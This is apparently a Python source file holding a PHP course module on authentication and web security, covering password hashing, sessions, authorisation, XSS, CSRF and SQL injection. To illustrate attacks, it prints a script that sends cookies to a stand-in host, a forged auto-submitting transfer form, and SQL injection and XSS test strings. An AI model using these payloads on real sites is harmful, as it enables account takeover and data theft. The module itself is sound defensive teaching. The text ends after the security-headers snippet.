"""PHP-101 Module 14: Authentication and Web Security."""

from h import A, C, L, MOD, Q, links

# ---------------------------------------------------------------------------------------------------------------
# Lesson 1: passwords and login
# ---------------------------------------------------------------------------------------------------------------
L1_BODY = r"""
## Learning objectives

By the end of this lesson you will be able to:

- explain why passwords must be hashed with a slow, salted algorithm and never stored as plain text or MD5,
- use `password_hash()`, `password_verify()`, `password_needs_rehash()` and `password_get_info()`,
- build a registration and login service on top of PDO with prepared statements,
- give login errors that do not reveal which accounts exist, and slow down password guessing.

## Authentication versus authorisation

Two words are often confused:

| Term | Question it answers | Example |
|---|---|---|
| **Authentication** | *Who are you?* | Checking an email address and password, a one-time code, a passkey |
| **Authorisation** | *What are you allowed to do?* | Only editors may delete posts; users may edit only their own profile |

This lesson is about authentication. The next lesson adds sessions and authorisation on top of it.

## Why plain hashing is not enough

A database is eventually copied, leaked or backed up somewhere less protected than production. If it holds
plain-text passwords, every user is compromised at once, and because people reuse passwords, so are their
accounts on other sites. Storing a fast hash such as `md5($password)` or `sha1($password)` is only slightly
better: a modern graphics card computes billions of MD5 hashes per second, so common passwords are recovered
almost immediately, and identical passwords produce identical hashes, which reveals who shares a password.

A password hash for storage needs three properties:

1. **A unique random salt per password**, so equal passwords produce different hashes and precomputed tables
   are useless.
2. **A deliberately slow algorithm with a tunable cost**, so each guess is expensive for an attacker.
3. **A self-describing format**, so the algorithm, cost and salt are stored with the hash and can be upgraded later.

PHP's password API gives you all three with two functions. You never generate salts yourself.

## The password API

```php
$hash = password_hash($plainPassword, PASSWORD_DEFAULT);   // store this string (VARCHAR(255))
$ok   = password_verify($plainPassword, $hash);            // true or false
```

| Function | Purpose |
|---|---|
| `password_hash($password, $algo, $options)` | Creates a salted hash. `PASSWORD_DEFAULT` is currently bcrypt; `PASSWORD_ARGON2ID` is available when PHP is built with Argon2 support. |
| `password_verify($password, $hash)` | Re-hashes the candidate with the salt and cost stored in `$hash` and compares in constant time. |
| `password_needs_rehash($hash, $algo, $options)` | Returns `true` when the stored hash uses an older algorithm or cost than you now want. |
| `password_get_info($hash)` | Returns the algorithm name and options stored in a hash. |

A bcrypt hash looks like `$2y$10$` followed by 53 characters: `2y` is the bcrypt variant, `10` is the cost
(2 to the power 10 rounds), then the 22-character salt and the 31-character hash. Always store the whole
string in a column of at least 255 characters so a future, longer algorithm still fits.

Bcrypt only uses the first 72 bytes of a password. That is rarely a problem for typed passwords, but do not
pre-hash or concatenate secrets in front of the password, which can push the user's part past the limit.

### Upgrading hashes over time

Hardware gets faster, so the cost should go up over the years. You cannot re-hash stored hashes (you do not know
the passwords), but you can do it at the one moment you do know the password: a successful login.

```php
if (password_verify($password, $user['password_hash'])) {
    if (password_needs_rehash($user['password_hash'], PASSWORD_DEFAULT, ['cost' => 12])) {
        $newHash = password_hash($password, PASSWORD_DEFAULT, ['cost' => 12]);
        // UPDATE users SET password_hash = :hash WHERE id = :id
    }
}
```

## A registration and login service

A login system is a small amount of code, but each line matters. The service below keeps all SQL in prepared
statements (Module 13), normalises email addresses, enforces a minimum length, and counts failed logins so
that an account locks after repeated wrong guesses.

### Rules worth copying

- **Normalise identifiers** (`strtolower(trim($email))`) both when registering and when logging in, otherwise
  `Asha@Example.com` and `asha@example.com` become two accounts.
- **Validate on the server** with `filter_var($email, FILTER_VALIDATE_EMAIL)`; browser validation can be skipped.
- **Prefer length over complexity rules.** A long passphrase is stronger than `P@ssw0rd`. Many guidelines
  ask for at least 8 characters and allow up to 64 or more; this course uses 10. Rejecting very common
  passwords is more useful than demanding symbols.
- **Same message for "no such user" and "wrong password".** Different messages let an attacker discover
  which emails are registered (user enumeration).
- **Throttle guesses.** Count failures per account (and in real systems also per IP address) and lock or
  delay after a limit. A locked account should be unlockable through a password reset or by an administrator.
- **Unique constraint in the database.** The `UNIQUE` index on `email` is the real guarantee against duplicates;
  the `SELECT` before the `INSERT` only provides a friendly message.

## Common mistakes

- Comparing `password_hash($input) === $storedHash`. A new random salt makes every hash different, so this is
  never true. Always use `password_verify()`.
- Storing `md5()`, `sha1()` or `hash('sha256', ...)` of a password. These are fast general-purpose hashes.
- A `VARCHAR(60)` column for the hash. It fits bcrypt today but truncates longer future formats.
- Telling the visitor "this email is not registered" on the login form.
- Logging request bodies that contain passwords, or emailing passwords to users.
- Trimming or otherwise changing the password itself. Users may deliberately use spaces.
"""

L1_EX1 = C(
    "Hashing and verifying a password",
    r"""<?php
declare(strict_types=1);

$password = 'correct horse battery';
$hash = password_hash($password, PASSWORD_DEFAULT);

echo 'Prefix: ' . substr($hash, 0, 4) . PHP_EOL;
echo 'Length: ' . strlen($hash) . PHP_EOL;
echo 'Right password: ' . var_export(password_verify($password, $hash), true) . PHP_EOL;
echo 'Wrong password: ' . var_export(password_verify('Correct horse battery', $hash), true) . PHP_EOL;

$second = password_hash($password, PASSWORD_DEFAULT);
echo 'Same hash twice: ' . var_export($hash === $second, true) . PHP_EOL;
echo 'Second also verifies: ' . var_export(password_verify($password, $second), true) . PHP_EOL;

$info = password_get_info($hash);
echo 'Algorithm: ' . $info['algoName'] . PHP_EOL;
echo 'Cost: ' . $info['options']['cost'] . PHP_EOL;
echo 'Needs rehash at cost 12: '
    . var_export(password_needs_rehash($hash, PASSWORD_DEFAULT, ['cost' => 12]), true) . PHP_EOL;
""",
    r"""
Prefix: $2y$
Length: 60
Right password: true
Wrong password: false
Same hash twice: false
Second also verifies: true
Algorithm: bcrypt
Cost: 10
Needs rehash at cost 12: true
""",
    r"""
- `password_hash()` creates a bcrypt hash. The hash itself is random, so the program prints only its prefix
  and length, never the hash.
- `password_verify()` is case-sensitive: `Correct` with a capital C does not match.
- Hashing the same password twice gives two different strings (different salts), yet both verify. This is why
  you cannot look a user up by their password hash.
- `password_get_info()` reads the algorithm and cost from the stored string. PHP 8.3 uses cost 10 by default
  (PHP 8.4 raised the default to 12), so asking for cost 12 makes `password_needs_rehash()` return `true`.
""",
)

L1_EX2 = C(
    "Registration and login service with lockout",
    r"""<?php
declare(strict_types=1);

final class AuthService
{
    private const MAX_FAILURES = 3;
    private const MIN_LENGTH = 10;

    public function __construct(private PDO $db)
    {
    }

    public function register(string $email, string $password): string
    {
        $email = strtolower(trim($email));
        if (filter_var($email, FILTER_VALIDATE_EMAIL) === false) {
            return 'invalid email';
        }
        if (strlen($password) < self::MIN_LENGTH) {
            return 'password too short';
        }
        $check = $this->db->prepare('SELECT 1 FROM users WHERE email = ?');
        $check->execute([$email]);
        if ($check->fetchColumn() !== false) {
            return 'email already registered';
        }
        $insert = $this->db->prepare('INSERT INTO users (email, password_hash) VALUES (?, ?)');
        $insert->execute([$email, password_hash($password, PASSWORD_DEFAULT)]);
        return 'registered user #' . $this->db->lastInsertId();
    }

    public function login(string $email, string $password): string
    {
        $stmt = $this->db->prepare('SELECT id, password_hash, failed_logins FROM users WHERE email = ?');
        $stmt->execute([strtolower(trim($email))]);
        $user = $stmt->fetch(PDO::FETCH_ASSOC);

        if ($user === false) {
            return 'invalid email or password';
        }
        if ((int) $user['failed_logins'] >= self::MAX_FAILURES) {
            return 'account locked, reset your password';
        }
        if (!password_verify($password, $user['password_hash'])) {
            $this->db->prepare('UPDATE users SET failed_logins = failed_logins + 1 WHERE id = ?')
                ->execute([$user['id']]);
            return 'invalid email or password';
        }
        $this->db->prepare('UPDATE users SET failed_logins = 0 WHERE id = ?')->execute([$user['id']]);
        return 'welcome, user #' . $user['id'];
    }
}

$db = new PDO('sqlite::memory:');
$db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
$db->exec('CREATE TABLE users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    email TEXT NOT NULL UNIQUE,
    password_hash TEXT NOT NULL,
    failed_logins INTEGER NOT NULL DEFAULT 0
)');

$auth = new AuthService($db);
echo 'register: ' . $auth->register('Asha@Example.com', 'long-enough-pw') . PHP_EOL;
echo 'register: ' . $auth->register('asha@example.com', 'another-password') . PHP_EOL;
echo 'register: ' . $auth->register('not-an-email', 'long-enough-pw') . PHP_EOL;
echo 'register: ' . $auth->register('ben@example.com', 'short') . PHP_EOL;

echo 'login: ' . $auth->login(' ASHA@example.com ', 'long-enough-pw') . PHP_EOL;
echo 'login: ' . $auth->login('nobody@example.com', 'whatever-123') . PHP_EOL;
for ($attempt = 1; $attempt <= 3; $attempt++) {
    echo "wrong guess $attempt: " . $auth->login('asha@example.com', "guess-$attempt") . PHP_EOL;
}
echo 'correct after lock: ' . $auth->login('asha@example.com', 'long-enough-pw') . PHP_EOL;
""",
    r"""
register: registered user #1
register: email already registered
register: invalid email
register: password too short
login: welcome, user #1
login: invalid email or password
wrong guess 1: invalid email or password
wrong guess 2: invalid email or password
wrong guess 3: invalid email or password
correct after lock: account locked, reset your password
""",
    r"""
- The `users` table has a `UNIQUE` email and a `failed_logins` counter. SQLite in memory keeps the example
  self-contained; with MySQL only the DSN changes (Module 13).
- `register()` normalises the email, validates it, enforces a minimum length and checks for an existing
  account before inserting the `password_hash()` result. Every value reaches SQL through a `?` placeholder.
- The second registration differs only in letter case, and is correctly refused.
- `login()` normalises the same way, so `' ASHA@example.com '` finds user 1.
- An unknown email and a wrong password both answer `invalid email or password`.
- Each wrong password increments `failed_logins`; after three, even the correct password is refused until the
  account is reset. A successful login sets the counter back to 0.
- One weakness remains: when the email does not exist the function returns faster than when it has to run
  `password_verify()`. Careful systems call `password_verify()` against a dummy hash in that branch too, so the
  response time does not reveal which accounts exist.
""",
)

LESSON1 = L(
    "Password Hashing and a Secure Login Service", 50, L1_BODY, [L1_EX1, L1_EX2],
    links=links("password_hash", "password_verify", "owasp_passwords"),
)

# ---------------------------------------------------------------------------------------------------------------
# Lesson 2: sessions, remember-me tokens and authorisation
# ---------------------------------------------------------------------------------------------------------------
L2_BODY = r"""
## Learning objectives

By the end of this lesson you will be able to:

- keep a user logged in with a session and protect it against session fixation and hijacking,
- configure session cookies with `HttpOnly`, `Secure` and `SameSite`,
- implement a "remember me" token with a selector, a hashed validator and `hash_equals()`,
- write deny-by-default authorisation checks using roles, permissions and ownership.

## Logging in with a session

HTTP is stateless: after the password check, the server needs a way to recognise the same browser on the next
request. Module 8 introduced sessions; for authentication you store only the user id in the session, never the
password or the whole user record.

```php
session_start([
    'cookie_httponly' => true,    // JavaScript cannot read the session cookie
    'cookie_secure'   => true,    // only sent over HTTPS
    'cookie_samesite' => 'Lax',   // not sent with most cross-site requests
    'use_strict_mode' => true,    // refuse session ids the server did not create
]);

if ($loginOk) {
    session_regenerate_id(true);  // new id, delete the old session file
    $_SESSION['user_id'] = $userId;
    $_SESSION['logged_in_at'] = time();
}
```

### Session fixation

In a **session fixation** attack, the attacker obtains a valid session id (for example by visiting the site),
then tricks the victim into using that same id, perhaps through a crafted link on a badly configured server.
When the victim logs in, the attacker's copy of the id is now logged in too. The defence is one line: call
`session_regenerate_id(true)` whenever the privilege level changes, at login, logout and role changes. The old
id becomes useless. `use_strict_mode` additionally refuses ids that the server never issued.

### Logging out

```php
$_SESSION = [];
$params = session_get_cookie_params();
setcookie(session_name(), '', time() - 3600, $params['path'], $params['domain'], $params['secure'], $params['httponly']);
session_destroy();
```

Also expire sessions on the server: store `logged_in_at` and a last-activity time, and treat a session idle for
longer than your limit (for example 30 minutes) as logged out.

## Remember-me tokens

A session normally ends when the browser closes. "Remember me" needs a long-lived cookie, and that cookie is as
powerful as a password, so treat it like one:

| Part | Stored in the cookie | Stored in the database |
|---|---|---|
| **Selector** (random, 16 hex chars) | yes | yes, as lookup key |
| **Validator** (random, 64 hex chars) | yes | only `hash('sha256', $validator)` |
| User id, expiry | no | yes |

Why two parts? The selector lets you find the row with an indexed lookup. The validator is compared in
**constant time** with `hash_equals()`, so the time taken does not reveal how many leading characters matched.
Storing only the validator's hash means a database leak does not hand out working cookies. Rotate the token on
every use, and if a selector arrives with a wrong validator, delete that row: it suggests the cookie was stolen.

`random_bytes()` is a cryptographically secure source; `rand()` and `mt_rand()` are predictable and must never
be used for tokens.

## Authorisation: deny by default

Once you know who the user is, every action must check whether they may perform it, on the server, for every
request. Hiding a button in the HTML is not access control: the request can be sent without the button.

A simple and robust model:

- **Roles** group **permissions** (`editor` has `post.delete`).
- Code checks **permissions**, not role names, so adding a role never requires touching every `if`.
- Some permissions depend on **ownership** (`post.update.own` versus `post.update.any`).
- Anything not explicitly allowed is refused, including unknown roles.

Broken access control (a user reading `/invoice?id=124` that belongs to someone else) is the most common
vulnerability class in the OWASP Top 10, so the ownership check is not optional.

## Common mistakes

- Forgetting `session_regenerate_id(true)` after login.
- Storing `is_admin` in a cookie or hidden form field, where the user can change it.
- Generating tokens with `uniqid()`, `rand()` or `md5(time())`.
- Comparing secret tokens with `==` or `===` instead of `hash_equals()`.
- Checking permissions only in the page that shows a link, not in the code that performs the action.
- Keeping remember-me tokens valid forever and never rotating them.
"""

L2_EX1 = C(
    "Remember-me tokens with selector and hashed validator",
    r"""<?php
declare(strict_types=1);

final class RememberMeStore
{
    /** @var array<string, array{user_id: int, validator_hash: string}> */
    private array $rows = [];

    public function issue(int $userId): string
    {
        $selector = bin2hex(random_bytes(8));
        $validator = bin2hex(random_bytes(32));
        $this->rows[$selector] = [
            'user_id' => $userId,
            'validator_hash' => hash('sha256', $validator),
        ];
        return $selector . ':' . $validator;
    }

    public function consume(string $cookie): ?int
    {
        $parts = explode(':', $cookie, 2);
        if (count($parts) !== 2) {
            return null;
        }
        [$selector, $validator] = $parts;
        $row = $this->rows[$selector] ?? null;
        if ($row === null) {
            return null;
        }
        unset($this->rows[$selector]);
        if (!hash_equals($row['validator_hash'], hash('sha256', $validator))) {
            return null;
        }
        return $row['user_id'];
    }

    public function count(): int
    {
        return count($this->rows);
    }
}

$store = new RememberMeStore();
$cookie = $store->issue(42);
echo 'Cookie length: ' . strlen($cookie) . PHP_EOL;
echo 'Stored tokens: ' . $store->count() . PHP_EOL;

$userId = $store->consume($cookie);
echo 'Valid cookie -> user ' . var_export($userId, true) . PHP_EOL;
$cookie = $store->issue($userId);
echo 'Rotated, stored tokens: ' . $store->count() . PHP_EOL;

echo 'Old cookie replayed -> ' . var_export($store->consume('0000000000000000:abc'), true) . PHP_EOL;

[$selector] = explode(':', $cookie);
$forged = $selector . ':' . str_repeat('0', 64);
echo 'Forged validator -> ' . var_export($store->consume($forged), true) . PHP_EOL;
echo 'Stored tokens after forgery: ' . $store->count() . PHP_EOL;
echo 'Malformed cookie -> ' . var_export($store->consume('garbage'), true) . PHP_EOL;
""",
    r"""
Cookie length: 81
Stored tokens: 1
Valid cookie -> user 42
Rotated, stored tokens: 1
Old cookie replayed -> NULL
Forged validator -> NULL
Stored tokens after forgery: 0
Malformed cookie -> NULL
""",
    r"""
- `issue()` creates an 8-byte selector and a 32-byte validator with `random_bytes()` and turns them into hex
  (16 and 64 characters). The cookie is `selector:validator`, 81 characters. Only the SHA-256 of the validator
  is stored; an array stands in for the database table.
- `consume()` splits the cookie, finds the row by selector and **removes it immediately**, so every token is
  single-use. It then compares hashes with `hash_equals()`.
- After a valid use the application logs the user in and issues a fresh token: still exactly one stored token.
- A selector that does not exist returns `null`.
- A real selector with a forged validator also returns `null`, and because the row was removed, the stolen
  selector cannot be tried again. A production system would also warn the user or end their other sessions.
- `var_export(null, true)` prints `NULL`. The program never prints token values, because they are random.
""",
)

L2_EX2 = C(
    "Permissions, roles and ownership checks",
    r"""<?php
declare(strict_types=1);

const ROLE_PERMISSIONS = [
    'viewer' => ['post.read'],
    'author' => ['post.read', 'post.create', 'post.update.own'],
    'editor' => ['post.read', 'post.create', 'post.update.own', 'post.update.any', 'post.delete'],
];

function can(array $user, string $permission, ?array $post = null): bool
{
    $granted = ROLE_PERMISSIONS[$user['role']] ?? [];

    if ($permission === 'post.update') {
        if (in_array('post.update.any', $granted, true)) {
            return true;
        }
        return $post !== null
            && in_array('post.update.own', $granted, true)
            && $post['author_id'] === $user['id'];
    }
    return in_array($permission, $granted, true);
}

$users = [
    ['id' => 1, 'name' => 'Vic', 'role' => 'viewer'],
    ['id' => 2, 'name' => 'Ana', 'role' => 'author'],
    ['id' => 3, 'name' => 'Eli', 'role' => 'editor'],
    ['id' => 4, 'name' => 'Gus', 'role' => 'guest'],
];
$anasPost = ['id' => 10, 'author_id' => 2];
$elisPost = ['id' => 11, 'author_id' => 3];

foreach ($users as $user) {
    $answers = [];
    foreach (['post.read', 'post.create', 'post.delete'] as $permission) {
        $answers[] = $permission . '=' . (can($user, $permission) ? 'yes' : 'no');
    }
    $answers[] = 'edit#10=' . (can($user, 'post.update', $anasPost) ? 'yes' : 'no');
    $answers[] = 'edit#11=' . (can($user, 'post.update', $elisPost) ? 'yes' : 'no');
    printf("%-4s %-7s %s\n", $user['name'], $user['role'], implode(' ', $answers));
}
""",
    r"""
Vic  viewer  post.read=yes post.create=no post.delete=no edit#10=no edit#11=no
Ana  author  post.read=yes post.create=yes post.delete=no edit#10=yes edit#11=no
Eli  editor  post.read=yes post.create=yes post.delete=yes edit#10=yes edit#11=yes
Gus  guest   post.read=no post.create=no post.delete=no edit#10=no edit#11=no
""",
    r"""
- `ROLE_PERMISSIONS` maps each role to the permissions it grants. Code elsewhere asks `can($user, 'post.delete')`
  and never compares role names directly.
- `?? []` makes an unknown role (`guest`) hold no permissions at all: deny by default.
- `post.update` is special: editors may update any post, authors only posts where `author_id` equals their own
  id. The `$post` argument is required for that check, and a missing post means "no".
- `in_array(..., true)` uses strict comparison, so a value like `0` or `'1'` can never accidentally match.
- `printf("%-4s %-7s %s\n", ...)` left-aligns the name in 4 columns and the role in 7, which lines up the table.
""",
)

LESSON2 = L(
    "Sessions, Remember-Me Tokens and Authorisation", 50, L2_BODY, [L2_EX1, L2_EX2],
    links=links("session_regen", "session_security", "owasp_session"),
)

# ---------------------------------------------------------------------------------------------------------------
# Lesson 3: XSS and CSRF
# ---------------------------------------------------------------------------------------------------------------
L3_BODY = r"""
## Learning objectives

By the end of this lesson you will be able to:

- explain how cross-site scripting (XSS) happens and why it is so damaging,
- escape output correctly for HTML text, HTML attributes, URLs and inline JavaScript,
- explain cross-site request forgery (CSRF) and protect forms with synchronizer tokens and `SameSite` cookies.

## Cross-site scripting (XSS)

XSS happens when data that came from a user is placed into a page without escaping, so the browser treats it as
code. Imagine a comment form that stores this text:

```html
<script>fetch('https://evil.example/steal?c=' + document.cookie)</script>
```

If the comment page prints it with `echo $comment;`, every visitor's browser runs the script in the context of
your site. The script can read the page, perform actions as the visitor, or show a fake login form.

| Type | Where the payload lives |
|---|---|
| **Stored** | Saved in your database (comments, profile names) and shown to other users |
| **Reflected** | In the current request, e.g. `search.php?q=<script>...` printed back on the results page |
| **DOM-based** | Created entirely in the browser by JavaScript that copies URL data into the page |

### Escape on output, for the right context

The rule is: **store the original data, escape it at the moment you print it**, using an escaping function for
the exact place it goes. There is no single "make it safe" function.

| Context | Example | Use |
|---|---|---|
| HTML text | `<p>HERE</p>` | `htmlspecialchars($v, ENT_QUOTES \| ENT_SUBSTITUTE, 'UTF-8')` |
| Quoted HTML attribute | `<input value="HERE">` | the same `htmlspecialchars(...)`; always quote attributes |
| URL parameter | `href="/search?q=HERE"` | `rawurlencode($v)`, then `htmlspecialchars` for the attribute |
| Whole URL from a user | `href="HERE"` | allow only `http`/`https` schemes, then `htmlspecialchars` |
| JavaScript data | `<script>const d = HERE;</script>` | `json_encode($v, JSON_HEX_TAG \| JSON_HEX_AMP \| JSON_HEX_APOS \| JSON_HEX_QUOT)` |

`htmlspecialchars()` converts `&`, `<`, `>`, `"` and, with `ENT_QUOTES`, `'` into entities. `ENT_SUBSTITUTE`
replaces invalid UTF-8 instead of returning an empty string. Since PHP 8.1 `ENT_QUOTES | ENT_SUBSTITUTE` is
the default, but writing it out documents your intent and protects code that runs on older versions.

Most projects define a tiny helper, usually called `e()`, and use it everywhere a value is printed. Template
engines such as Twig or Blade escape automatically for the same reason.

A **Content-Security-Policy** header (Lesson 4) is a second layer: even if an escaping mistake slips through, a
strict policy can stop inline scripts from running.

## Cross-site request forgery (CSRF)

Browsers automatically attach cookies to requests for a site, even when the request is started by **another**
site. If a user is logged in to your bank and visits a malicious page containing

```html
<form action="https://bank.example/transfer" method="post">
  <input type="hidden" name="to" value="attacker"><input type="hidden" name="amount" value="5000">
</form>
<script>document.forms[0].submit();</script>
```

the browser sends the user's session cookie with the forged request. The server sees a logged-in user asking
for a transfer. That is CSRF: the attacker cannot read the response, but the action still happens.

### Defences

1. **Synchronizer token.** When rendering a form, put a random secret token in a hidden field and also in the
   user's session. On submission, compare them with `hash_equals()`. The attacker's page cannot read your
   page, so it cannot know the token.
2. **`SameSite` cookies.** `SameSite=Lax` (the default in modern browsers) stops cookies being sent on most
   cross-site POST requests; `Strict` stops them on all cross-site requests. Use it as a second layer, not as
   the only defence.
3. **Use the right HTTP method.** Never change state on a `GET` request (`delete.php?id=5`), because links and
   images can trigger GETs from anywhere.

```php
<form method="post" action="/transfer">
    <input type="hidden" name="csrf_token" value="<?= e($_SESSION['csrf_token']) ?>">
    ...
</form>
```

## Common mistakes

- Escaping on input (`htmlspecialchars()` before saving) and then printing the data in a JSON API or a CSV
  file, where the entities are wrong; or escaping twice and showing `&amp;amp;`.
- Unquoted attributes: `<input value=<?= e($v) ?>>`. A space in the value starts a new attribute.
- Putting user data inside `<script>` with `htmlspecialchars()` instead of `json_encode()`.
- Trusting `strip_tags()` as an XSS defence; it is not designed for that.
- Checking the CSRF token with `==`, or accepting the request when the token field is missing.
- Using the same CSRF token in a URL, where it ends up in logs and `Referer` headers.
"""

L3_EX1 = C(
    "Context-aware output escaping",
    r"""<?php
declare(strict_types=1);

function e(string $value): string
{
    return htmlspecialchars($value, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function safe_url(string $url): string
{
    $scheme = strtolower((string) parse_url($url, PHP_URL_SCHEME));
    return in_array($scheme, ['http', 'https'], true) ? $url : '#';
}

$comment = '<script>alert("hacked")</script>';
$name = "O'Brien & Sons";
$attribute = '" onmouseover="alert(1)';
$search = 'fish & chips';
$note = '</script><b>bold</b>';

echo '<p>' . e($comment) . '</p>' . PHP_EOL;
echo '<p>' . e($name) . '</p>' . PHP_EOL;
echo '<input value="' . e($attribute) . '">' . PHP_EOL;
echo '<a href="/search?q=' . e(rawurlencode($search)) . '">search</a>' . PHP_EOL;
echo '<script>const data = '
    . json_encode(['note' => $note], JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT)
    . ';</script>' . PHP_EOL;
echo '<a href="' . e(safe_url('https://example.com/docs?a=1&b=2')) . '">docs</a>' . PHP_EOL;
echo '<a href="' . e(safe_url('JavaScript:alert(1)')) . '">profile</a>' . PHP_EOL;
""",
    r"""
<p>&lt;script&gt;alert(&quot;hacked&quot;)&lt;/script&gt;</p>
<p>O&#039;Brien &amp; Sons</p>
<input value="&quot; onmouseover=&quot;alert(1)">
<a href="/search?q=fish%20%26%20chips">search</a>
<script>const data = {"note":"\u003C\/script\u003E\u003Cb\u003Ebold\u003C\/b\u003E"};</script>
<a href="https://example.com/docs?a=1&amp;b=2">docs</a>
<a href="#">profile</a>
""",
    r"""
- `e()` wraps `htmlspecialchars()` with explicit flags and encoding. The script tag becomes harmless text:
  `<` turns into `&lt;`, `"` into `&quot;`.
- `O'Brien & Sons` shows that `'` becomes `&#039;` and `&` becomes `&amp;`.
- The attribute attack tries to close `value="` and add an event handler. Escaped quotes keep everything inside
  the attribute value.
- `rawurlencode()` turns the space into `%20` and `&` into `%26`, so the search term stays one parameter.
- Inside `<script>`, `json_encode()` with the `JSON_HEX_*` flags writes `<`, `>`, `&`, `'` and `"` as `\u003C`
  style escapes, so `</script>` cannot end the script block early. `json_encode()` also escapes `/` as `\/`.
- `safe_url()` only lets `http` and `https` URLs through. `JavaScript:` (any letter case) becomes `#`. The good
  URL is still passed through `e()`, which turns its `&` into `&amp;`, the correct form inside an attribute.
""",
)

L3_EX2 = C(
    "CSRF synchronizer tokens",
    r"""<?php
declare(strict_types=1);

function csrf_token(array &$session): string
{
    if (!isset($session['csrf_token'])) {
        $session['csrf_token'] = bin2hex(random_bytes(32));
    }
    return $session['csrf_token'];
}

function csrf_valid(array $session, array $post): bool
{
    $sent = $post['csrf_token'] ?? null;
    return is_string($sent)
        && isset($session['csrf_token'])
        && hash_equals($session['csrf_token'], $sent);
}

function handle_transfer(array $session, array $post): string
{
    if (!csrf_valid($session, $post)) {
        return '403 Forbidden: invalid CSRF token';
    }
    return '200 OK: transferred ' . (int) $post['amount'];
}

$session = [];                       // stands in for $_SESSION
$token = csrf_token($session);
echo 'Token length: ' . strlen($token) . PHP_EOL;
echo 'Same token for the next form: ' . var_export(csrf_token($session) === $token, true) . PHP_EOL;

echo 'Genuine form:   ' . handle_transfer($session, ['amount' => '50', 'csrf_token' => $token]) . PHP_EOL;
echo 'No token:       ' . handle_transfer($session, ['amount' => '5000']) . PHP_EOL;
echo 'Guessed token:  ' . handle_transfer($session, ['amount' => '5000', 'csrf_token' => str_repeat('a', 64)]) . PHP_EOL;
echo 'Array injected: ' . handle_transfer($session, ['amount' => '5000', 'csrf_token' => ['x']]) . PHP_EOL;
echo 'Other session:  ' . handle_transfer([], ['amount' => '5000', 'csrf_token' => $token]) . PHP_EOL;
""",
    r"""
Token length: 64
Same token for the next form: true
Genuine form:   200 OK: transferred 50
No token:       403 Forbidden: invalid CSRF token
Guessed token:  403 Forbidden: invalid CSRF token
Array injected: 403 Forbidden: invalid CSRF token
Other session:  403 Forbidden: invalid CSRF token
""",
    r"""
- `$session` simulates `$_SESSION`, and the arrays passed to `handle_transfer()` simulate `$_POST`, so the logic
  runs on the command line. In a real page you would call `csrf_token($_SESSION)`.
- `csrf_token()` takes the session **by reference** (`&$session`) so it can store a new token. One token per
  session is enough for most applications; it is reused for every form.
- `csrf_valid()` refuses a missing token, a token that is not a string (a crafted `csrf_token[]=x` request makes
  PHP build an array), and a session without a token. Only then does it call `hash_equals()`, which requires two
  strings and compares in constant time.
- The last line simulates a forged request from another site arriving with a different session: the session has
  no matching token, so it is refused.
- `(int) $post['amount']` converts the posted string; real code would validate the amount properly (Lesson 4).
""",
)

LESSON3 = L(
    "Preventing XSS and CSRF", 50, L3_BODY, [L3_EX1, L3_EX2],
    links=links("htmlspecialchars", "owasp_xss", "owasp_csrf"),
)

# ---------------------------------------------------------------------------------------------------------------
# Lesson 4: SQL injection, validation, configuration
# ---------------------------------------------------------------------------------------------------------------
L4_BODY = r"""
## Learning objectives

By the end of this lesson you will be able to:

- show how SQL injection works and remove it with prepared statements,
- handle dynamic identifiers (sort columns, directions) with allow-lists,
- validate input with allow-lists, `filter_var()` and regular expressions,
- check uploaded files safely, keep secrets out of source code and send basic security headers,
- name the categories of the OWASP Top 10 and map them to defences from this course.

## SQL injection

SQL injection happens when user input is pasted into the text of an SQL statement. The database cannot tell
where your SQL ends and the user's data begins, so specially crafted input changes the query itself.

```php
// VULNERABLE
$sql = "SELECT * FROM accounts WHERE username = '$username'";
```

With `$username = "x' OR '1'='1"` the statement becomes `... WHERE username = 'x' OR '1'='1'`, which is true
for every row. Other payloads can read other tables with `UNION SELECT`, or, with drivers that allow several
statements, modify data.

### The fix: prepared statements

```php
$stmt = $pdo->prepare('SELECT * FROM accounts WHERE username = :username');
$stmt->execute(['username' => $username]);
```

The SQL text is sent and parsed first; the value is sent separately and is only ever treated as data. This is
the complete fix for **values**. Escaping functions and "removing quotes" are not reliable substitutes.

Placeholders cannot stand for **identifiers** (table or column names) or keywords such as `ASC`/`DESC`. When a
user chooses a sort order, map their choice through an **allow-list** of known-good SQL fragments, as the
first example shows.

Also run your application with a database account that has only the privileges it needs (no `DROP`, no access
to other databases), so a mistake has a smaller blast radius.

## Input validation

Validation answers "is this value acceptable for this field?" and is about correctness as much as security.

- **Validate on the server**, always. HTML `required`, `maxlength` and JavaScript checks are conveniences.
- **Prefer allow-lists** ("country must be one of IN, GB, US, DE") over block-lists ("must not contain `<`").
- **Check type, length, range and format**: `filter_var($v, FILTER_VALIDATE_INT, ['options' => [...]])`,
  `FILTER_VALIDATE_EMAIL`, anchored regular expressions such as `/^[a-z0-9_]{3,20}$/`.
- **Validation does not replace escaping.** A valid name such as `O'Brien` must still be escaped in HTML and
  bound as a parameter in SQL.
- Return clear, field-specific messages and keep the user's other input so they can correct it.

## File uploads

Uploads are dangerous because a file is stored on your server and may later be served back.

| Risk | Defence |
|---|---|
| A PHP script uploaded and executed | Store uploads **outside** the web root, or in a folder where PHP execution is disabled |
| Fake file type (`shell.png` containing PHP) | Check the real content with `finfo`, not the client-supplied `$_FILES['x']['type']` |
| Path tricks in the name (`../../index.php`) | Never use the original name; generate your own (`bin2hex(random_bytes(16)) . '.png'`) |
| Huge files | Check `size` in PHP and set `upload_max_filesize`/`post_max_size` in `php.ini` |
| Overwriting other users' files | Generated names, per-user folders, database records of ownership |

Move the file with `move_uploaded_file($_FILES['avatar']['tmp_name'], $target)`, which also verifies that the
file really came from an upload.

## Secrets and configuration

- Keep database passwords, API keys and signing keys **out of source code** and out of Git. Read them from
  environment variables (`getenv('DB_PASSWORD')`) or a config file stored outside the web root and listed in
  `.gitignore`.
- In production set `display_errors=Off` and `log_errors=On`: error pages must not show paths, SQL or stack
  traces to visitors.
- Keep PHP and Composer dependencies up to date; `composer audit` reports known vulnerable packages.

## Security headers

Headers tell the browser to apply extra protections:

```php
header('Content-Security-Policy: default-src \'self\'');   // block inline and third-party scripts
header('X-Content-Type-Options: nosniff');                   // do not guess content types
header('X-Frame-Options: DENY');                             // no framing (clickjacking)
header('Referrer-Policy: strict-origin-when-cross-origin');
header('Strict-Transport-Security: max-age=31536000');       // HTTPS only, once HTTPS works
```

